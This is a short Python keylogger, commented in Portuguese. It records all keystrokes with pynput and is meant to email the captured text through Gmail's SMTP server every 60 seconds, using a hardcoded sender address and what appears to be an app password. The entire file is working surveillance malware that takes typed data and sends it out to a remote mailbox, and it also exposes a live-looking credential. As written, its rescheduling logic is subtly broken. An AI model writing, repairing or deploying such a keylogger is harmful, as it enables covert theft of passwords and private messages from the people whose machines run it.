from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer
keylog = ""

#CONFIG DE EMAIL

email_origem = 'testeekeylogger@gmail.com'
email_destino= 'testeekeylogger@gmail.com'
senha_email = 'twso mvkc kjtg iimk'

def enviar_email():
    global keylog
    if keylog:
        msg = MIMEText(keylog)
        msg['Subject'] = 'Dados do Keylogger'
        msg['From'] = email_origem
        msg['To'] = email_destino

        try:
            server = smtplib.SMTP('smtp.gmail.com', 587)
            server.starttls()
            server.login(email_origem, senha_email)
            server.sendmail(email_origem, email_destino, msg.as_string())
            server.quit()
        except Exception as e:
            print(f"Erro ao enviar email: {e}")

        keylog = ""

        # agendar envio a cada 60 segundos
        Timer(60, enviar_email).start()

def on_press(key):
    global keylog
    try:
        keylog += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            keylog += ' '
        elif key == keyboard.Key.enter:
            keylog += '\n'
        elif key == keyboard.Key.backspace:
            keylog += '[<]'
        else:
            keylog += f'[{key}]'

# Inicia o keylogger e o envio automático de emails

with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()